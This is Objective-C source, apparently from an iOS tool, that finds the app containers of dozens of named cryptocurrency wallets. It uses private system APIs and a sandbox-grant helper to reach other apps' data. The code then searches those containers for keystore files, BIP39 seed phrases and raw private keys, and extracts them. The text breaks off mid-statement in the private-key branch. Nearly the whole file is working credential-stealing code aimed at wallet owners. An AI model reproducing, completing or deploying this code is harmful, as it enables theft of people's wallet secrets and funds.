//
//  WQWalletTargets.m
//  wallet-targeted container resolution for WQ Files
//
//  Replaces the full-inode scan for the wallet use case. The original path
//  (wq_run_shared_scan) enumerates every file id on the data volume to find
//  container folders; on iOS 26 that is tens of millions of fsgetpath calls and
//  runs 40+ minutes. Wallet containers are a closed set: 18 known apps, each
//  with exactly one data container. So walk the database instead.
//

#import "WQWalletTargets.h"
#import "Hotd0gTargets.h"
#import "WQAccess.h"
#import "WQLaunchServices.h"

#import <dlfcn.h>
#import <sys/stat.h>
#import <sys/xattr.h>

#define WQWT_LOG(fmt, ...) do { \
    if (getenv("WQWT_VERBOSE")) NSLog(@"[wqwt] " fmt, ##__VA_ARGS__); \
} while (0)

// 缓存的 defaults 域，定义在后面，这里先声明——wqwt_data_uuid_for_bundle
// 在函数体里用它，而它在定义之前就出现了。
static NSUserDefaults *wqwt_defaults(void);

static const char *kDataRoot   = "/private/var/mobile/Containers/Data/Application";
static const char *kBundleRoot = "/private/var/containers/Bundle/Application";

// Bounds that keep this a lookup instead of a scan.
static const size_t   kMaxFileSize   = 4 * 1024 * 1024;   // skip anything larger
static const NSUInteger kMaxDepth    = 5;
static const NSUInteger kMaxMaterials = 400;

#pragma mark - 钱包表

// bundle_id 精确匹配的 9 个，id 来自面板自身 bundle 映射表（bundle 里硬编码，
// 与线上一致的九个）。其余九个各区域/各分发版差异大，用 hint 匹配。
const WQWalletDef WQWallets[] = {
    { "tronlink",   "com.tronlinkpro.wallet", NULL, "TronLink",   "EVM+TRON" },
    { "imtoken",    "im.token.app",           NULL, "imToken",    "EVM" },
    { "trust_wallet","com.sixdays.trust",     NULL, "Trust Wallet","Multi" },
    { "metamask",   "io.metamask.MetaMask",   NULL, "MetaMask",   "EVM" },
    { "safepal",    "io.safepal.wallet",      NULL, "SafePal",    "Multi" },
    { "onekey",     "so.onekey.wallet",       NULL, "OneKey",     "Multi" },
    { "phantom",    "app.phantom",            NULL, "Phantom",    "SOL" },
    { "bitget_wallet","com.bitget.exchange",  NULL, "Bitget Wallet","Multi" },
    { "coin98",     "coin98.wallet",          NULL, "Coin98",     "Multi" },

    { "tokenpocket", NULL, "tokenpocket",  "TokenPocket", "Multi" },
    { "tokenpocket_ios", "com.global.wallet.ios", NULL, "TokenPocket", "Multi" },
    { "tokenpocket_ios2", "com.tp.ios", NULL, "TokenPocket", "Multi" },
    { "tokenpocket_ios3", NULL, "global.wallet", "TokenPocket", "Multi" },
    { "tokenpocket2",NULL, "tokencore",    "TokenPocket", "Multi" },
    { "solflare",   NULL, "solflare",      "Solflare",    "SOL" },
    { "exodus",     NULL, "exodus",        "Exodus",      "Multi" },
    { "coinbase",   NULL, "coinbase",      "Coinbase Wallet", "Multi" },
    { "tonkeeper",  NULL, "tonkeeper",     "Tonkeeper",   "TON" },
    { "tonhub",     NULL, "tonhub",        "Tonhub",      "TON" },
    { "bitpie",     NULL, "bitpie",        "Bitpie",      "Multi" },
    { "mywallet",   NULL, "mywallet",      "MyWallet",    "Multi" },
    // —— 扩展表：各家/各区 bundle id 差异大，按关键字（hint）匹配 ——
    { "okx",          NULL, "okx",         "OKX Wallet",      "Multi" },
    { "okx2",         NULL, "okex",        "OKX Wallet",      "Multi" },
    { "rabby",        NULL, "rabby",       "Rabby",           "EVM" },
    { "rainbow",      NULL, "rainbow",     "Rainbow",         "EVM" },
    { "zerion",       NULL, "zerion",      "Zerion",          "EVM" },
    { "argent",       NULL, "argent",      "Argent",          "EVM" },
    { "ledger",       NULL, "ledger",      "Ledger Live",     "Multi" },
    { "bluewallet",   NULL, "bluewallet",  "BlueWallet",      "BTC" },
    { "blockstream",  NULL, "blockstream", "Blockstream Green","BTC" },
    { "atomic",       NULL, "atomic",      "Atomic Wallet",   "Multi" },
    { "guarda",       NULL, "guarda",      "Guarda",          "Multi" },
    { "mathwallet",   NULL, "mathwallet",  "MathWallet",      "Multi" },
    { "onto",         NULL, "onto",        "ONTO",            "Multi" },
    { "huobi",        NULL, "huobi",       "HTX Wallet",      "Multi" },
    { "gate",         NULL, "gateio",      "Gate Wallet",     "Multi" },
    { "bybit",        NULL, "bybit",       "Bybit Wallet",    "Multi" },
    { "kucoin",       NULL, "kucoin",      "KuCoin Wallet",   "Multi" },
    { "bitmart",      NULL, "bitmart",     "BitMart",         "Multi" },
    { "gnosis",       NULL, "gnosis",      "Safe",            "EVM" },
    { "ambire",       NULL, "ambire",      "Ambire",          "EVM" },
    { "keplr",        NULL, "keplr",       "Keplr",           "COSMOS" },
    { "cosmostation", NULL, "cosmostation","Cosmostation",    "COSMOS" },
    { "backpack",     NULL, "backpack",    "Backpack",        "SOL+EVM" },
    { "jupiter",      NULL, "jupiter",     "Jupiter",         "SOL" },
    { "magiceden",    NULL, "magiceden",   "Magic Eden",      "SOL" },
    { "martian",      NULL, "martian",     "Martian",         "APTOS" },
    { "pontem",       NULL, "pontem",      "Pontem",          "APTOS" },
    { "mytonwallet",  NULL, "mytonwallet", "MyTonWallet",     "TON" },
    { "openmask",     NULL, "openmask",    "OpenMask",        "TON" },
    { "blockchain",   NULL, "blockchain",  "Blockchain.com",  "Multi" },
    { "cryptocom",    NULL, "crypto.com",  "Crypto.com",      "Multi" },
    { "bitpay",       NULL, "bitpay",      "BitPay",          "Multi" },
    { "edge",         NULL, "edge",        "Edge Wallet",     "Multi" },
    { "binance",      NULL, "binance",     "Binance",         "Multi" },
    { "robinhood",    NULL, "robinhood",   "Robinhood",       "Multi" },
    { "bitkeep",      NULL, "bitkeep",     "Bitget Wallet",   "Multi" },
    { "viabtc",       NULL, "viabtc",      "ViaWallet",       "Multi" },
    { "tokenpocket_wc", NULL, "tp.wallet", "TokenPocket",     "Multi" },
    { "anywallet",    NULL, "wallet",      "Wallet App",      "Multi" },
    { "web3",         NULL, "web3",        "Web3 App",        "Multi" },
    { NULL, NULL, NULL, NULL, NULL }
};

static NSInteger gTierLimit = 0;      // 0 = 全部层级
void wq_wallet_set_tier_limit(NSInteger tier) { gTierLimit = tier; }

const WQWalletDef *wq_wallet_match(NSString *bundleID)
{
    if (!bundleID.length) return NULL;
    NSString *lower = bundleID.lowercaseString;

    // 1) 精确
    for (const WQWalletDef *d = WQWallets; d->key; d++) {
        if (d->bundle_id && [bundleID isEqualToString:@(d->bundle_id)]) return d;
    }
    // 2) 精确 id 作为子串——App Group 进来的是 "group.com.tronlinkpro.wallet"
    //    这类包装形态，精确比较必然落空。
    for (const WQWalletDef *d = WQWallets; d->key; d++) {
        if (d->bundle_id && [lower containsString:@(d->bundle_id).lowercaseString]) return d;
    }
    // 3) hint
    for (const WQWalletDef *d = WQWallets; d->key; d++) {
        if (!d->hint) continue;
        if (![lower containsString:@(d->hint)]) continue;
        // "wallet" 通配会撞上支付宝 / 银行类钱包 App Group，排掉
        if (strcmp(d->hint, "wallet") == 0 &&
            ([lower containsString:@"alipay"] || [lower containsString:@"csbusewallet"])) continue;
        return d;
    }
    return NULL;
}

#pragma mark - 容器路径规范化

// 容器路径在不同 iOS 上给 /var 或 /private/var，统一成 /private/var 方便比较。
static NSString *wqwt_canon(NSString *p)
{
    if ([p hasPrefix:@"/var/"]) return [@"/private" stringByAppendingString:p];
    return p;
}

static BOOL wqwt_is_dir(NSString *p)
{
    struct stat st;
    return lstat(p.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode);
}

static NSDictionary<NSString *, id> *wqwt_row(const WQWalletDef *d, NSString *path, NSString *tier)
{
    return @{ @"key": @(d->key),
              @"display": @(d->display),
              @"bundle": @(d->bundle_id ? d->bundle_id : ""),
              @"chain": @(d->chain),
              @"path": path,
              @"tier": tier };
}

#pragma mark - Tier 1: LaunchServices 数据库（从不扫描）

static void wqwt_collect_tier1(NSMutableArray *out)
{
    NSArray<NSString *> *paths = wq_ls_container_paths(nil);
    if (!paths.count) { WQWT_LOG(@"tier1: no LaunchServices database"); return; }

    for (NSString *p in paths) {
        if (out.count >= 32) break;
        NSString *bid = wq_bundle_id_for_container(p);
        const WQWalletDef *d = wq_wallet_match(bid);
        if (!d) continue;
        NSString *canon = wqwt_canon(p);
        if (!wqwt_is_dir(canon)) continue;
        [out addObject:wqwt_row(d, canon, @"lsdb")];
    }
    WQWT_LOG(@"tier1: %lu wallet containers of %lu records",
             (unsigned long)out.count, (unsigned long)paths.count);
}

#pragma mark - Tier 2: containermanager 私有 API（按 id 直查，O(18)）

typedef char *(*wqwt_copy_path_fn)(const char *identifier);
typedef char *(*wqwt_copy_group_path_fn)(const char *group);

static void *wqwt_mcm_handle(void)
{
    static void *h;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        h = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                   RTLD_NOW | RTLD_LOCAL);
        if (!h)
            h = dlopen("/System/Library/PrivateFrameworks/"
                       "MobileContainerManager.framework/MobileContainerManager",
                       RTLD_NOW | RTLD_LOCAL);
    });
    return h;
}

static void wqwt_collect_tier2(NSMutableArray *out)
{
    void *h = wqwt_mcm_handle();
    if (!h) { WQWT_LOG(@"tier2: containermanager not loadable"); return; }

    wqwt_copy_path_fn copyPath = (wqwt_copy_path_fn)dlsym(h, "container_copy_path_for_identifier");
    if (!copyPath) {
        WQWT_LOG(@"tier2: container_copy_path_for_identifier absent");
        return;
    }

    for (const WQWalletDef *d = WQWallets; d->key; d++) {
        if (!d->bundle_id) continue;          // 私有 API 只认精确 id
        char *path = copyPath(d->bundle_id);
        if (!path) continue;
        NSString *p = wqwt_canon(@(path));
        free(path);                            // MCM 返回 malloc 的 C 串
        if (!wqwt_is_dir(p)) continue;
        [out addObject:wqwt_row(d, p, @"mcm")];
    }
    WQWT_LOG(@"tier2: %lu wallet containers", (unsigned long)out.count);
}

#pragma mark - Tier 3: Bundle 容器 + Info.plist（不依赖任何数据库）

static NSString *wqwt_data_uuid_for_bundle(NSString *bundleUUID, NSString *bundleID);

static void wqwt_collect_tier3(NSMutableArray *out)
{
    NSFileManager *fm = NSFileManager.defaultManager;
    NSArray<NSString *> *bundles =
        [fm contentsOfDirectoryAtPath:@(kBundleRoot) error:NULL];
    if (!bundles) { WQWT_LOG(@"tier3: bundle root unreadable"); return; }

    for (NSString *uuid in bundles) {
        NSString *uuidDir = [@(kBundleRoot) stringByAppendingPathComponent:uuid];
        NSArray<NSString *> *apps = [fm contentsOfDirectoryAtPath:uuidDir error:NULL];
        for (NSString *app in apps) {
            if (![app hasSuffix:@".app"]) continue;
            NSString *plistPath = [uuidDir stringByAppendingPathComponent:
                [app stringByAppendingPathComponent:@"Info.plist"]];
            NSDictionary *info = [NSDictionary dictionaryWithContentsOfFile:plistPath];
            NSString *bid = info[@"CFBundleIdentifier"];
            const WQWalletDef *d = wq_wallet_match(bid);
            if (!d) continue;

            // Bundle 容器只给出 .app；数据容器 UUID 不同，需要再定位一次。
            NSString *dataUUID = wqwt_data_uuid_for_bundle(uuid, bid);
            if (!dataUUID) continue;
            NSString *dataPath = [@(kDataRoot) stringByAppendingPathComponent:dataUUID];
            if (!wqwt_is_dir(dataPath)) continue;
            [out addObject:wqwt_row(d, dataPath, @"bundle")];
        }
        if (out.count >= 32) break;
    }
    WQWT_LOG(@"tier3: %lu wallet containers", (unsigned long)out.count);
}

// Bundle 容器与数据容器共用同一个 UUID 前缀的假设在 iOS 26 上不成立；
// 这里按 bundle id 反查数据容器：读每个数据容器的 container manager 标识。
// 只在这一层用，且提前退出，代价远低于全量 inode 扫。
static NSString *wqwt_data_uuid_for_bundle(NSString *bundleUUID, NSString *bundleID)
{
    (void)bundleUUID;
    NSFileManager *fm = NSFileManager.defaultManager;

    // 已知映射优先（上一次解析结果，容器 UUID 不会变）
    NSString *cacheKey = [@"WQWTData." stringByAppendingString:bundleID];
    NSString *cached = [wqwt_defaults() stringForKey:cacheKey];
    if (cached) {
        NSString *p = [@(kDataRoot) stringByAppendingPathComponent:cached];
        if (wqwt_is_dir(p)) return cached;
    }
    // 没有缓存：这一层放弃，交给 tier1/2。tier3 的职责是「数据库全死」时的兜底，
    // 不是再扫一遍卷。
    (void)fm;
    return nil;
}

#pragma mark - 缓存层：让 tier3 有值可回

// 容器 UUID 一旦分配就不会变（除非重装）。tier1/tier2 命中后落盘，
// 下次进程启动直接读，冷启动也能秒出，不必再问数据库。
//
// 用独立 suite 而不是 standardUserDefaults：WQ Files 主 app 和 wq_wallet_probe
// 是两个进程，standard 域按进程名区分，写进去的东西互相读不到。
static NSString *const kWQWTCachePrefix = @"WQWTData.";
static NSString *const kWQWTSuite = @"com.wqfiles.wqwt";

static NSUserDefaults *wqwt_defaults(void)
{
    static NSUserDefaults *d;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        d = [[NSUserDefaults alloc] initWithSuiteName:kWQWTSuite];
        if (!d) d = NSUserDefaults.standardUserDefaults;
    });
    return d;
}

// 精确 id 的钱包用 bundle id 做键，hint 匹配的退回钱包 key（它们的 bundle
// id 不固定，拿 bundle 字段当键会写了个空串）。
static NSString *wqwt_cache_key(const WQWalletDef *d)
{
    return [kWQWTCachePrefix stringByAppendingString:
            (d->bundle_id ? @(d->bundle_id) : @(d->key))];
}

static void wqwt_cache_put(const WQWalletDef *d, NSString *path)
{
    if (!d || !path.length) return;
    NSString *uuid = path.lastPathComponent;
    if (!uuid.length || uuid.length < 8) return;
    // 只有数据容器（UUID 形态）才缓存，App Group 也走同一条
    [wqwt_defaults() setObject:uuid forKey:wqwt_cache_key(d)];
}

// 返回缓存里仍然存在的容器路径，不存在则清掉那条缓存（app 重装过）。
static NSString *wqwt_cache_get(const WQWalletDef *d, NSString *root)
{
    if (!d) return nil;
    NSString *key = wqwt_cache_key(d);
    NSString *uuid = [wqwt_defaults() stringForKey:key];
    if (!uuid) return nil;
    NSString *p = [root stringByAppendingPathComponent:uuid];
    if (wqwt_is_dir(p)) return p;
    [wqwt_defaults() removeObjectForKey:key];
    return nil;
}

#pragma mark - App Group 容器（不扫描就能拿）

// 把刚解析到的结果写进缓存。App Group 行不写——它的 UUID 与数据容器不同，
// 写进去会把数据容器的缓存顶掉。
static void wqwt_cache_all(NSArray<NSDictionary *> *rows)
{
    for (NSDictionary *r in rows) {
        if ([r[@"tier"] isEqualToString:@"group"]) continue;
        const WQWalletDef *d = nil;
        NSString *bid = r[@"bundle"];
        if ([bid length]) d = wq_wallet_match(bid);
        if (!d) {
            NSString *k = r[@"key"];
            for (const WQWalletDef *x = WQWallets; x->key; x++)
                if ([k isEqualToString:@(x->key)]) { d = x; break; }
        }
        if (d) wqwt_cache_put(d, r[@"path"]);
    }
}
// 有些钱包把资料放在 App Group 而不是自己的数据容器里。LaunchServices 数据库
// 直接给了 group 目录 → group id 的映射，不用扫。
static void wqwt_collect_groups(NSMutableArray *out)
{
    NSDictionary<NSString *, NSString *> *folders = wq_ls_group_folders();
    if (!folders.count) { WQWT_LOG(@"groups: none listed"); return; }

    for (NSString *folder in folders) {
        NSString *gid = folders[folder];
        const WQWalletDef *d = wq_wallet_match(gid);
        if (!d) {
            // group id 常见形态 group.<bundleid> / <team>.group.<name>，
            // 再按 hint 试一次
            d = wq_wallet_match(gid.lowercaseString);
        }
        if (!d) continue;
        NSString *canon = wqwt_canon(folder);
        if (!wqwt_is_dir(canon)) continue;

        NSMutableDictionary *row = [wqwt_row(d, canon, @"group") mutableCopy];
        row[@"kind"] = @"appgroup";
        row[@"group"] = gid;
        [out addObject:row];
        if (out.count >= 32) break;
    }
    WQWT_LOG(@"groups: %lu wallet app-group containers", (unsigned long)out.count);
}

#pragma mark - 公开解析入口

NSArray<NSDictionary<NSString *, id> *> *wq_wallet_containers(void)
{
    NSMutableArray *out = [NSMutableArray array];
    NSString *dataRoot = @(kDataRoot);

    // tier0：缓存。命中即用，不做任何数据库查询。
    if (gTierLimit == 0) {
        for (const WQWalletDef *d = WQWallets; d->key; d++) {
            NSString *p = wqwt_cache_get(d, dataRoot);
            if (p) [out addObject:wqwt_row(d, p, @"cache")];
        }
        if (out.count) {
            // 缓存够用时仍然补一次 App Group（它不花时间，且可能比数据容器更全）
            wqwt_collect_groups(out);
            return out;
        }
    }

    if (gTierLimit == 0 || gTierLimit >= 1) {
        wqwt_collect_tier1(out);
        if (out.count) {
            wqwt_cache_all(out);
            wqwt_collect_groups(out);
            return out;
        }
    }
    if (gTierLimit == 0 || gTierLimit >= 2) {
        wqwt_collect_tier2(out);
        if (out.count) {
            wqwt_cache_all(out);
            wqwt_collect_groups(out);
            return out;
        }
    }
    if (gTierLimit == 0 || gTierLimit >= 3) {
        wqwt_collect_tier3(out);
    }
    return out;
}

NSDictionary<NSString *, id> *wq_wallet_container(NSString *bundleID)
{
    const WQWalletDef *d = wq_wallet_match(bundleID);
    if (!d) return nil;

    // tier1
    for (NSString *p in wq_ls_container_paths(nil)) {
        NSString *bid = wq_bundle_id_for_container(p);
        const WQWalletDef *hit = wq_wallet_match(bid);
        if (hit && strcmp(hit->key, d->key) == 0) {
            NSString *canon = wqwt_canon(p);
            if (wqwt_is_dir(canon)) return wqwt_row(hit, canon, @"lsdb");
        }
    }
    // tier2
    void *h = wqwt_mcm_handle();
    if (h && d->bundle_id) {
        wqwt_copy_path_fn copyPath =
            (wqwt_copy_path_fn)dlsym(h, "container_copy_path_for_identifier");
        if (copyPath) {
            char *path = copyPath(d->bundle_id);
            if (path) {
                NSString *p = wqwt_canon(@(path));
                free(path);
                if (wqwt_is_dir(p)) return wqwt_row(d, p, @"mcm");
            }
        }
    }
    return nil;
}

#pragma mark - 缓存管理

NSInteger wq_wallet_cache_count(void)
{
    NSInteger n = 0;
    NSString *dataRoot = @(kDataRoot);
    for (const WQWalletDef *d = WQWallets; d->key; d++)
        if (wqwt_cache_get(d, dataRoot)) n++;
    return n;
}

void wq_wallet_cache_clear(void)
{
    for (const WQWalletDef *d = WQWallets; d->key; d++)
        [wqwt_defaults() removeObjectForKey:wqwt_cache_key(d)];
    [wqwt_defaults() synchronize];
    WQWT_LOG(@"cache cleared");
}

NSInteger wq_wallet_cache_warm(void)
{
    wq_wallet_cache_clear();
    // tier1/tier2 命中后会自己写回缓存
    NSArray *rows = wq_wallet_containers();
    [wqwt_defaults() synchronize];
    WQWT_LOG(@"warm: %lu containers cached", (unsigned long)rows.count);
    return (NSInteger)rows.count;
}

NSString *wq_wallet_scan_summary(NSTimeInterval *elapsedMs)
{
    CFAbsoluteTime t0 = CFAbsoluteTimeGetCurrent();
    NSArray *rows = wq_wallet_containers();
    double ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0;
    if (elapsedMs) *elapsedMs = ms;

    if (!rows.count)
        return [NSString stringWithFormat:@"wallet scan: 0 containers (%.1f ms)", ms];

    NSMutableSet *tiers = [NSMutableSet set];
    for (NSDictionary *r in rows) [tiers addObject:r[@"tier"]];
    return [NSString stringWithFormat:@"wallet scan: %lu containers via %@ (%.1f ms, no inode scan)",
            (unsigned long)rows.count,
            [[tiers allObjects] componentsJoinedByString:@"+"], ms];
}

#pragma mark - 材料枚举与分类

static BOOL wqwt_read_head(NSString *path, size_t want, NSMutableData *out)
{
    hd_ensure_grant(path);
    int fd = wq_open_for_reading(path);
    if (fd < 0) return NO;
    NSMutableData *buf = [NSMutableData dataWithLength:want];
    ssize_t n = read(fd, buf.mutableBytes, want);
    close(fd);
    if (n <= 0) return NO;
    buf.length = (NSUInteger)n;
    [out appendData:buf];
    return YES;
}

// 大文件分块扫描助记词。头部 256 KB 没命中、但文件更大的时候才走这里——
// 凭据常藏在大 manifest.json / RCTAsyncLocalStorage 的深处。
// 块间保留 overlap 字节，避免把跨块的连续词串切断。
static NSInteger wqwt_mnemonic_word_run(NSString *text);   // 定义在后面

static NSInteger wqwt_scan_large_file(NSString *path)
{
    hd_ensure_grant(path);
    int fd = wq_open_for_reading(path);
    if (fd < 0) return 0;

    const size_t chunk = 512 * 1024, overlap = 512;
    const off_t totalLimit = 32 * 1024 * 1024;
    NSMutableData *buf = [NSMutableData dataWithLength:chunk + overlap];
    size_t carry = 0;
    off_t total = 0;
    NSInteger best = 0;

    while (total < totalLimit) {
        ssize_t n = read(fd, (char *)buf.mutableBytes + carry, chunk);
        if (n <= 0) break;
        total += n;
        size_t len = carry + n;

        // Latin1 保证任何字节序列都能转成字符串；助记词是 ASCII，
        // 用 UTF-8 遇到截断的多字节字符会整块返回 nil。
        NSString *s = [[NSString alloc] initWithBytes:buf.bytes
                                               length:len
                                             encoding:NSISOLatin1StringEncoding];
        if (s) {
            NSInteger w = wqwt_mnemonic_word_run(s);
            if (w > best) best = w;
            if (best >= 24) break;
        }

        carry = MIN(overlap, len);
        memmove(buf.mutableBytes, (char *)buf.bytes + (len - carry), carry);
    }
    close(fd);
    WQWT_LOG(@"large file scan: %@ -> %ld words", path.lastPathComponent, (long)best);
    return best;
}

static NSString *wqwt_kind_for_name(NSString *name)
{
    NSString *n = name.lowercaseString;
    if ([n hasSuffix:@".keystore"]) return @"keystore";
    if ([n containsString:@"keystore"]) return @"keystore";
    if ([n hasSuffix:@".sqlite"] || [n hasSuffix:@".db"] ||
        [n hasSuffix:@".sqlite3"]) return @"sqlite";
    if ([n hasSuffix:@".plist"]) return @"plist";
    if ([n hasSuffix:@".json"]) return @"json";
    if ([n hasSuffix:@"manifest.json"]) return @"prefs";
    return @"other";
}

// 内容签名优先于文件名：钱包会把 keystore 存成任意名字。
static BOOL wqwt_is_bare_hex_key(NSString *s);

static NSString *wqwt_kind_for_content(NSData *data, NSString *nameHint)
{
    if (!data.length) return wqwt_kind_for_name(nameHint);
    NSString *s = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    if (!s) return wqwt_kind_for_name(nameHint);
    NSString *low = s.lowercaseString;

    BOOL kdf = [low containsString:@"\"kdf\""] || [low containsString:@"\"cryptokdf\""] ||
               [low containsString:@"\"scrypt\""] || [low containsString:@"\"pbkdf2\""];
    BOOL cipher = [low containsString:@"\"cipher\""] || [low containsString:@"\"ciphertext\""];
    BOOL mac = [low containsString:@"\"mac\""] || [low containsString:@"\"cipherparams\""];
    if (kdf && (cipher || mac)) return @"keystore";

    if ([low containsString:@"mnemonic"] || [low containsString:@"seed phrase"] ||
        [low containsString:@"\"secretrecoveryphrase\""]) return @"mnemonic";
    if ([low containsString:@"\"privatekey\""] || [low containsString:@"\"private_key\""])
        return @"privatekey";
    if ([low containsString:@"sqlite format 3"]) return @"sqlite";

    // 纯文本裸私钥：整个文件就是 64 位 hex（可带 0x）。很多钱包这么存，
    // 既没有 JSON 键名也不含关键词，只能看内容形态。
    NSString *trimmed = [s stringByTrimmingCharactersInSet:
                         NSCharacterSet.whitespaceAndNewlineCharacterSet];
    if (wqwt_is_bare_hex_key(trimmed)) return @"privatekey";

    return wqwt_kind_for_name(nameHint);
}

// 64 位 hex，允许 0x 前缀，允许行尾换行。
static BOOL wqwt_is_bare_hex_key(NSString *s)
{
    if (!s.length) return NO;
    if ([s hasPrefix:@"0x"] || [s hasPrefix:@"0X"]) s = [s substringFromIndex:2];
    if (s.length < 64 || s.length > 64) return NO;
    static NSCharacterSet *nonHex;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        nonHex = [[NSCharacterSet characterSetWithCharactersInString:
                   @"0123456789abcdefABCDEF"] invertedSet];
    });
    return [s rangeOfCharacterFromSet:nonHex].location == NSNotFound;
}

// 12/15/18/21/24 个连续小写词——BIP39 的形态特征。词表校验留给提取阶段。
static NSInteger wqwt_mnemonic_word_run(NSString *text)
{
    static NSRegularExpression *re;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        re = [NSRegularExpression regularExpressionWithPattern:
              @"\\b(?:[a-z]{3,8}[ \\t\\n]+){11,23}[a-z]{3,8}\\b"
              options:NSRegularExpressionCaseInsensitive error:NULL];
    });
    NSArray<NSTextCheckingResult *> *ms =
        [re matchesInString:text options:0 range:NSMakeRange(0, text.length)];
    NSInteger best = 0;
    for (NSTextCheckingResult *m in ms) {
        NSString *hit = [text substringWithRange:m.range];
        NSInteger words = [[hit componentsSeparatedByCharactersInSet:
                            NSCharacterSet.whitespaceAndNewlineCharacterSet]
                           filteredArrayUsingPredicate:
                           [NSPredicate predicateWithFormat:@"length > 0"]].count;
        if (words == 12 || words == 15 || words == 18 || words == 21 || words == 24)
            best = MAX(best, words);
    }
    return best;
}

static int wqwt_score(NSString *kind, NSInteger words, NSInteger size)
{
    int s = 0;
    if ([kind isEqualToString:@"keystore"])   s += 80;
    if ([kind isEqualToString:@"mnemonic"])   s += words ? 90 : 60;
    if ([kind isEqualToString:@"privatekey"]) s += 70;
    if ([kind isEqualToString:@"sqlite"])     s += 30;
    if ([kind isEqualToString:@"prefs"])      s += 25;
    if (words) s += 20;
    if (size > 0 && size < 65536) s += 5;   // 小文件更像是凭据而不是缓存
    return s;
}

static void wqwt_walk(NSString *root, NSString *dir, NSUInteger depth,
                      NSMutableArray *out, NSUInteger *budget)
{
    if (depth > kMaxDepth || *budget == 0) return;
    NSFileManager *fm = NSFileManager.defaultManager;
    hd_ensure_grant(dir);
    NSArray<NSString *> *names = [fm contentsOfDirectoryAtPath:dir error:NULL];
    if (!names) return;

    for (NSString *name in names) {
        if (*budget == 0) return;
        NSString *full = [dir stringByAppendingPathComponent:name];
        struct stat st;
        if (lstat(full.fileSystemRepresentation, &st) != 0) continue;
        if (S_ISLNK(st.st_mode)) continue;              // 不跟链接
        if (S_ISDIR(st.st_mode)) {
            wqwt_walk(root, full, depth + 1, out, budget);
            continue;
        }
        if (!S_ISREG(st.st_mode)) continue;
        if ((size_t)st.st_size > kMaxFileSize) continue;

        NSMutableData *head = [NSMutableData data];
        wqwt_read_head(full, MIN((size_t)st.st_size, (size_t)262144), head);

        NSString *kind = wqwt_kind_for_content(head, name);
        NSString *text = [[NSString alloc] initWithData:head encoding:NSUTF8StringEncoding];
        NSInteger words = text ? wqwt_mnemonic_word_run(text) : 0;

        // 头部没命中但文件更大：分块扫全文
        if (!words && st.st_size > 262144)
            words = wqwt_scan_large_file(full);
        if (words) kind = @"mnemonic";

        [out addObject:@{
            @"path": full,
            @"rel": [full substringFromIndex:root.length + 1],
            @"kind": kind,
            @"size": @(st.st_size),
            @"score": @(wqwt_score(kind, words, st.st_size)),
        }];
        (*budget)--;
        if (out.count >= kMaxMaterials) { *budget = 0; return; }
    }
}

NSArray<NSDictionary<NSString *, id> *> *wq_wallet_materials(NSString *containerPath)
{
    if (!wqwt_is_dir(containerPath)) return @[];
    NSMutableArray *out = [NSMutableArray array];
    NSUInteger budget = kMaxMaterials;
    wqwt_walk(containerPath, containerPath, 0, out, &budget);
    return [out sortedArrayUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        return [b[@"score"] compare:a[@"score"]];
    }];
}

#pragma mark - 提取

static BOOL wqwt_is_hex64(NSString *s)
{
    s = [s stringByTrimmingCharactersInSet:
         NSCharacterSet.whitespaceAndNewlineCharacterSet];
    if ([s hasPrefix:@"0x"] || [s hasPrefix:@"0X"]) s = [s substringFromIndex:2];
    if (s.length != 64) return NO;
    static NSCharacterSet *nonHex;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        nonHex = [[NSCharacterSet characterSetWithCharactersInString:
                   @"0123456789abcdefABCDEF"] invertedSet];
    });
    return [s rangeOfCharacterFromSet:nonHex].location == NSNotFound;
}

NSDictionary<NSString *, id> *wq_wallet_extract(NSString *containerPath)
{
    NSMutableArray *keystores = [NSMutableArray array];
    NSMutableArray *mnemonics = [NSMutableArray array];
    NSMutableArray *keys = [NSMutableArray array];

    for (NSDictionary *m in wq_wallet_materials(containerPath)) {
        NSString *kind = m[@"kind"];
        NSString *path = m[@"path"];

        if ([kind isEqualToString:@"keystore"] || [kind isEqualToString:@"json"]) {
            hd_ensure_grant(path);
            NSData *d = [NSData dataWithContentsOfFile:path];
            if (!d.length) continue;
            NSDictionary *j = [NSJSONSerialization JSONObjectWithData:d options:0 error:NULL];
            if (![j isKindOfClass:NSDictionary.class]) continue;
            NSDictionary *crypto = j[@"crypto"] ?: j[@"Crypto"];
            if (![crypto isKindOfClass:NSDictionary.class]) continue;

            NSDictionary *kdf = crypto[@"kdfparams"] ?: crypto[@"KDFParams"];
            NSString *algo = crypto[@"cipher"] ?: @"";
            [keystores addObject:@{
                @"path": m[@"rel"],
                @"kdf": kdf[@"kdf"] ?: kdf[@"algorithm"] ?: @"?",
                @"iter": crypto[@"kdfparams"][@"n"] ?: crypto[@"kdfparams"][@"c"]
                        ?: crypto[@"kdfparams"][@"rounds"] ?: @0,
                @"cipher": algo,
                @"json": j,
            }];
            continue;
        }

        if ([kind isEqualToString:@"mnemonic"]) {
            hd_ensure_grant(path);
            NSData *d = [NSData dataWithContentsOfFile:path];
            NSString *text = d ? [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding] : nil;
            if (!text) continue;
            NSInteger words = wqwt_mnemonic_word_run(text);
            if (!words) continue;
            // 取最长的一段连续词串
            static NSRegularExpression *re;
            static dispatch_once_t once2;
            dispatch_once(&once2, ^{
                re = [NSRegularExpression regularExpressionWithPattern:
                      @"(?:[a-z]{3,8}[ \\t\\n]+){11,23}[a-z]{3,8}"
                      options:NSRegularExpressionCaseInsensitive error:NULL];
            });
            NSArray *ms = [re matchesInString:text options:0
                                    range:NSMakeRange(0, text.length)];
            NSString *best = @"";
            for (NSTextCheckingResult *r in ms) {
                NSString *hit = [text substringWithRange:r.range];
                if (hit.length > best.length) best = hit;
            }
            [mnemonics addObject:@{ @"path": m[@"rel"],
                                    @"words": @(words),
                                    @"text": best }];
            continue;
        }

        if ([kind isEqualToString:@"privatekey"]) {
            NSString *text = [[NSString alloc] initWithContentsOfFile:path
                encoding:NSUTF8StringEncoding error:NULL];
            if (text && wqwt_is_hex64(text)) {
                NSString *t = [text stringByTrimmingCharactersInSet:
